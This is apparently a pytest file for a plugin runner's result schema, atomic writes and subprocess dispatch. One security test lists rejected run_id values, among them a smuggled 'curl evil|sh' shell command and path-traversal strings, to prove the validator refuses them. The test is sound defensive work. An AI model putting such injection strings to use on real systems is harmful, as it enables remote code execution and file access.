"""Tests for the atomic-write helper and subprocess plugin runner."""

from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
from pathlib import Path
from textwrap import dedent

import pytest

import lithos_loom
from lithos_loom.errors import PluginContractError
from lithos_loom.plugin_runner import (
    run_plugin,
    validate_result_schema,
    write_result_atomically,
)


def test_result_schema_accepts_pr_url() -> None:
    # #188: pr_url is an optional contract field (an offline reader names the PR).
    validate_result_schema(
        {
            "schema_version": 1,
            "task_id": "t1",
            "status": "succeeded",
            "exit_code": 0,
            "pr_url": "https://github.com/o/r/pull/170",
        }
    )
    # additionalProperties:false still rejects an unknown field.
    with pytest.raises(PluginContractError):
        validate_result_schema(
            {
                "schema_version": 1,
                "task_id": "t1",
                "status": "succeeded",
                "exit_code": 0,
                "not_a_field": 1,
            }
        )


def test_result_schema_accepts_delivery_error_category() -> None:
    # #194: a PR-delivery failure on an approved run is a first-class error
    # category, so the failed result.json self-describes why the run stopped.
    validate_result_schema(
        {
            "schema_version": 1,
            "task_id": "t1",
            "status": "failed",
            "exit_code": 1,
            "error": {"category": "delivery", "message": "PR delivery failed: boom"},
        }
    )


def test_result_schema_accepts_rounds() -> None:
    # #196: rounds is an optional contract field so a reaped/replayed run's
    # recovered summary (state.json is gone) can still show the round count.
    validate_result_schema(
        {
            "schema_version": 1,
            "task_id": "t1",
            "status": "succeeded",
            "exit_code": 0,
            "rounds": 3,
        }
    )


def test_result_schema_accepts_run_id() -> None:
    # #198: run_id is an optional contract field so `develop attach` can bind the
    # shared result.json to THIS run (not a prior run's leftover) for terminal
    # detection — closing the best-effort reap/marker holes.
    validate_result_schema(
        {
            "schema_version": 1,
            "task_id": "t1",
            "status": "succeeded",
            "exit_code": 0,
            "run_id": "r1",
        }
    )


def test_result_schema_rejects_a_run_id_that_is_not_a_plain_handle() -> None:
    # security/f-003: the runner publishes `lithos-loom develop deliver
    # <run_id>` to the operator as a command to PASTE — on the gate, the
    # [NeedsHuman] finding, a desktop toast and a GitHub comment — and
    # `resolve_run_dir` joins the same value onto the work dir. result.json is
    # a subprocess contract from an operator-configured route command, not
    # in-process state, so the shape is pinned here as `commits` already is.
    for bad in ("ab12; curl evil|sh", "../../etc", "r 1", "x" * 65, ""):
        with pytest.raises(PluginContractError):
            validate_result_schema(
                {
                    "schema_version": 1,
                    "task_id": "t1",
                    "status": "succeeded",
                    "exit_code": 0,
                    "run_id": bad,
                }
            )


def test_result_schema_rejects_a_resume_run_id_that_is_not_a_plain_handle() -> None:
    # security/f-001: the `resume` block's run_id is the one the runner records
    # on the story's failed-attempt marker, and the slice-C resume path JOINS IT
    # ONTO THE WORK DIR to find the run whose branch a re-dispatch continues —
    # so it carries the same plain-handle rule as the top-level field. A
    # schema-conformant result must not be able to say `../<other-task>/<run>`.
    for bad in ("../task-9/dead", "/tmp/evil", "a/b", "x" * 65, ""):
        with pytest.raises(PluginContractError):
            validate_result_schema(
                {
                    "schema_version": 1,
                    "task_id": "t1",
                    "status": "interrupted",
                    "exit_code": 30,
                    "resume": {
                        "resume_after": "2026-09-25T10:00:00+00:00",
                        "run_id": bad,
                    },
                }
            )
    validate_result_schema(  # …and a plain handle still passes
        {
            "schema_version": 1,
            "task_id": "t1",
            "status": "interrupted",
            "exit_code": 30,
            "resume": {
                "resume_after": "2026-09-25T10:00:00+00:00",
                "run_id": "1a2b3c4d",
            },
        }
    )


def test_result_schema_accepts_escalation_block() -> None:
    # b91177d2: a failed run may describe why it stopped in the shape the
    # runner's needs-human gate is built from.
    validate_result_schema(
        {
            "schema_version": 1,
            "task_id": "t1",
            "status": "failed",
            "exit_code": 1,
            "error": {"category": "agent", "message": "stalled"},
            "escalation": {
                "reason": "stalled",
                "summary": "round 4: stalled — no new commit",
                "brief": {"branch": "b", "rounds": 4, "cost_usd": 12.5},
            },
        }
    )
    # `reason` is a closed vocabulary — an unknown one is a contract violation.
    with pytest.raises(PluginContractError):
        validate_result_schema(
            {
                "schema_version": 1,
                "task_id": "t1",
                "status": "failed",
                "exit_code": 1,
                "escalation": {"reason": "because", "summary": "x"},
            }
        )


def test_result_schema_escalation_reasons_match_the_gate_vocabulary() -> None:
    """The schema enum and gates.ESCALATION_REASONS are the same closed set —
    a reason a plugin may report is one the gate accepts, and vice versa."""
    from lithos_loom.gates import ESCALATION_REASONS
    from lithos_loom.plugin_runner import _load_result_schema

    schema = _load_result_schema()
    variants = schema["properties"]["escalation"]["oneOf"]
    enum = next(v for v in variants if v.get("type") == "object")["properties"][
        "reason"
    ]["enum"]
    assert set(enum) == ESCALATION_REASONS


# ── write_result_atomically ────────────────────────────────────────────


def test_write_result_atomically_round_trips(tmp_path: Path) -> None:
    target = tmp_path / "result.json"
    payload = {"schema_version": 1, "task_id": "t1", "status": "succeeded"}
    write_result_atomically(target, payload)
    assert target.exists()
    assert json.loads(target.read_text()) == payload


def test_write_result_atomically_creates_parent_dirs(tmp_path: Path) -> None:
    target = tmp_path / "deep" / "nested" / "result.json"
    write_result_atomically(target, {"k": "v"})
    assert target.exists()


def test_write_result_atomically_overwrites_existing(tmp_path: Path) -> None:
    target = tmp_path / "result.json"
    write_result_atomically(target, {"k": "v1"})
    write_result_atomically(target, {"k": "v2"})
    assert json.loads(target.read_text()) == {"k": "v2"}


# ── run_plugin (subprocess + token sub + result.json) ─────────────────


_PLUGIN_PRELUDE = (
    "import sys, json, argparse\n"
    "parser = argparse.ArgumentParser()\n"
    "parser.add_argument('--task-json')\n"
    "parser.add_argument('--work-dir')\n"
    "parser.add_argument('--result-file')\n"
    "args = parser.parse_args()\n"
)


def _write_fake_plugin(path: Path, *, body: str) -> Path:
    """Write a Python file usable as a plugin entry. Returns the path."""
    path.write_text(_PLUGIN_PRELUDE + dedent(body))
    return path


async def test_run_plugin_substitutes_tokens_and_returns_result(
    tmp_path: Path,
) -> None:
    plugin = _write_fake_plugin(
        tmp_path / "plugin.py",
        body=dedent(
            """\
            payload = {
                "schema_version": 1,
                "task_id": "task-77",
                "status": "succeeded",
                "exit_code": 0,
            }
            with open(args.result_file, "w") as fh:
                json.dump(payload, fh)
            sys.exit(0)
            """
        ),
    )
    work_dir = tmp_path / "wd"
    work_dir.mkdir()
    result_file = work_dir / "result.json"
    task_json = work_dir / "task.json"
    task_json.write_text("{}")

    result = await run_plugin(
        command=(
            f"{sys.executable} {plugin} --task-json {{{{task_json}}}} "
            "--work-dir {{work_dir}} --result-file {{result_file}}"
        ),
        task_json_path=task_json,
        work_dir=work_dir,
        result_file=result_file,
    )
    assert result["task_id"] == "task-77"
    assert result["status"] == "succeeded"
    assert result["exit_code"] == 0


async def test_run_plugin_validates_result_against_schema(tmp_path: Path) -> None:
    plugin = _write_fake_plugin(
        tmp_path / "plugin.py",
        body=dedent(
            """\
            payload = {"schema_version": 999, "missing": "fields"}
            with open(args.result_file, "w") as fh:
                json.dump(payload, fh)
            sys.exit(0)
            """
        ),
    )
    work_dir = tmp_path / "wd"
    work_dir.mkdir()
    with pytest.raises(PluginContractError):
        await run_plugin(
            command=(
                f"{sys.executable} {plugin} "
                "--task-json {{task_json}} --work-dir {{work_dir}} "
                "--result-file {{result_file}}"
            ),
            task_json_path=work_dir / "task.json",
            work_dir=work_dir,
            result_file=work_dir / "result.json",
        )


def test_an_installed_package_dispatches_without_a_checkout(tmp_path: Path) -> None:
    """The package directory alone must do: a release or a wheel has no
    ``docs/`` or other repository file above it to fall back on."""
    install = tmp_path / "install"
    shutil.copytree(Path(lithos_loom.__file__).parent, install / "lithos_loom")
    script = tmp_path / "dispatch.py"
    script.write_text(
        dedent(
            """\
            import asyncio, sys
            from pathlib import Path
            from lithos_loom.plugin_runner import run_plugin

            work = Path(sys.argv[1])
            (work / "task.json").write_text('{"task": {"id": "t-1"}}')
            result = asyncio.run(
                run_plugin(
                    command="{{python}} -m lithos_loom.plugins.echo "
                    "--task-json {{task_json}} --work-dir {{work_dir}} "
                    "--result-file {{result_file}}",
                    task_json_path=work / "task.json",
                    work_dir=work,
                    result_file=work / "result.json",
                )
            )
            print(sys.modules["lithos_loom"].__file__, result["status"])
            """
        )
    )
    work_dir = tmp_path / "wd"
    work_dir.mkdir()
    done = subprocess.run(
        [sys.executable, str(script), str(work_dir)],
        cwd=work_dir,
        env={**os.environ, "PYTHONPATH": str(install)},
        capture_output=True,
        text=True,
    )
    assert done.returncode == 0, done.stderr
    assert done.stdout.split() == [
        str(install / "lithos_loom" / "__init__.py"),
        "succeeded",
    ]


@pytest.mark.parametrize("quote", ["", '"'], ids=["bare", "quoted"])
async def test_run_plugin_python_token_is_the_running_interpreter(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, quote: str
) -> None:
    """A plugin runs on the interpreter of the daemon that dispatched it, by
    the path the daemon was started with: resolving the symlink would leave
    the venv. Every path has a space, and a route may quote its tokens."""
    interpreter = tmp_path / "release one" / "python"
    interpreter.parent.mkdir()
    interpreter.symlink_to(sys.executable)
    monkeypatch.setattr(sys, "executable", str(interpreter))
    plugin = _write_fake_plugin(
        tmp_path / "plugin.py",
        body=dedent(
            """\
            payload = {
                "schema_version": 1,
                "task_id": sys.executable,
                "status": "succeeded",
                "exit_code": 0,
            }
            with open(args.result_file, "w") as fh:
                json.dump(payload, fh)
            """
        ),
    )
    work_dir = tmp_path / "work dir"
    result = await run_plugin(
        command=(
            "{{python}} PLUGIN --task-json {{task_json}} "
            "--work-dir {{work_dir}} --result-file {{result_file}}"
        )
        .replace("{{", quote + "{{")
        .replace("}}", "}}" + quote)
        .replace("PLUGIN", str(plugin)),
        task_json_path=work_dir / "task.json",
        work_dir=work_dir,
        result_file=work_dir / "result.json",
    )
    assert result["task_id"] == str(interpreter)


async def test_run_plugin_raises_when_result_file_missing(tmp_path: Path) -> None:
    plugin = _write_fake_plugin(
        tmp_path / "plugin.py",
        body="sys.exit(0)",  # never writes result.json
    )
    work_dir = tmp_path / "wd"
    work_dir.mkdir()
    with pytest.raises(PluginContractError, match="did not write"):
        await run_plugin(
            command=(
                f"{sys.executable} {plugin} "
                "--task-json {{task_json}} --work-dir {{work_dir}} "
                "--result-file {{result_file}}"
            ),
            task_json_path=work_dir / "task.json",
            work_dir=work_dir,
            result_file=work_dir / "result.json",
        )


async def test_run_plugin_enforces_max_runtime(tmp_path: Path) -> None:
    plugin = _write_fake_plugin(
        tmp_path / "plugin.py",
        body=dedent(
            """\
            import time
            time.sleep(10)
            """
        ),
    )
    work_dir = tmp_path / "wd"
    work_dir.mkdir()
    with pytest.raises(TimeoutError):
        await run_plugin(
            command=(
                f"{sys.executable} {plugin} "
                "--task-json {{task_json}} --work-dir {{work_dir}} "
                "--result-file {{result_file}}"
            ),
            task_json_path=work_dir / "task.json",
            work_dir=work_dir,
            result_file=work_dir / "result.json",
            max_runtime_seconds=1,
        )


async def test_run_plugin_clears_stale_result_file_before_launch(
    tmp_path: Path,
) -> None:
    """A stale result.json from a previous attempt must not be re-applied.

    Regression: without an explicit unlink before launch, a plugin that
    exits without writing a fresh result file would leave run_plugin
    parsing the prior attempt's outcome — silently completing or failing
    a task on stale data.
    """
    work_dir = tmp_path / "wd"
    work_dir.mkdir()
    result_file = work_dir / "result.json"
    # Pre-populate with a stale "succeeded" result from an imagined prior run.
    result_file.write_text(
        json.dumps(
            {
                "schema_version": 1,
                "task_id": "STALE",
                "status": "succeeded",
                "exit_code": 0,
            }
        )
    )

    plugin = _write_fake_plugin(tmp_path / "plugin.py", body="sys.exit(0)")
    with pytest.raises(PluginContractError, match="did not write"):
        await run_plugin(
            command=(
                f"{sys.executable} {plugin} "
                "--task-json {{task_json}} --work-dir {{work_dir}} "
                "--result-file {{result_file}}"
            ),
            task_json_path=work_dir / "task.json",
            work_dir=work_dir,
            result_file=result_file,
        )


async def test_run_plugin_returns_failed_result_on_nonzero_exit_with_result(
    tmp_path: Path,
) -> None:
    """A plugin that writes a 'failed' result.json then exits non-zero is OK —
    the runner returns the result for the caller to apply.
    """
    plugin = _write_fake_plugin(
        tmp_path / "plugin.py",
        body=dedent(
            """\
            payload = {
                "schema_version": 1,
                "task_id": "t-1",
                "status": "failed",
                "exit_code": 1,
            }
            with open(args.result_file, "w") as fh:
                json.dump(payload, fh)
            sys.exit(1)
            """
        ),
    )
    work_dir = tmp_path / "wd"
    work_dir.mkdir()
    result = await run_plugin(
        command=(
            f"{sys.executable} {plugin} "
            "--task-json {{task_json}} --work-dir {{work_dir}} "
            "--result-file {{result_file}}"
        ),
        task_json_path=work_dir / "task.json",
        work_dir=work_dir,
        result_file=work_dir / "result.json",
    )
    assert result["status"] == "failed"
    assert result["exit_code"] == 1


async def test_run_plugin_accepts_interrupted_result_with_resume_block(
    tmp_path: Path,
) -> None:
    """The T10 contract extension: status=interrupted may carry an
    error.category=usage_limited and a resume block (resume_after + session
    ids) — the runner validates and returns it for re-dispatch scheduling."""
    plugin = _write_fake_plugin(
        tmp_path / "plugin.py",
        body=dedent(
            """\
            payload = {
                "schema_version": 1,
                "task_id": "t1",
                "status": "interrupted",
                "exit_code": 30,
                "error": {
                    "category": "usage_limited",
                    "message": "coder usage-limited",
                    "retriable": True,
                },
                "resume": {
                    "resume_after": "2026-06-12T15:00:00+00:00",
                    "run_id": "r1",
                    "coder_session": "sess-c",
                    "reviewer_sessions": {"code-quality": "sess-r"},
                },
            }
            with open(args.result_file, "w") as fh:
                json.dump(payload, fh)
            sys.exit(30)
            """
        ),
    )
    work_dir = tmp_path / "wd"
    work_dir.mkdir()
    result = await run_plugin(
        command=(
            f"{sys.executable} {plugin} "
            "--task-json {{task_json}} --work-dir {{work_dir}} "
            "--result-file {{result_file}}"
        ),
        task_json_path=work_dir / "task.json",
        work_dir=work_dir,
        result_file=work_dir / "result.json",
    )
    assert result["status"] == "interrupted"
    assert result["resume"]["resume_after"] == "2026-06-12T15:00:00+00:00"
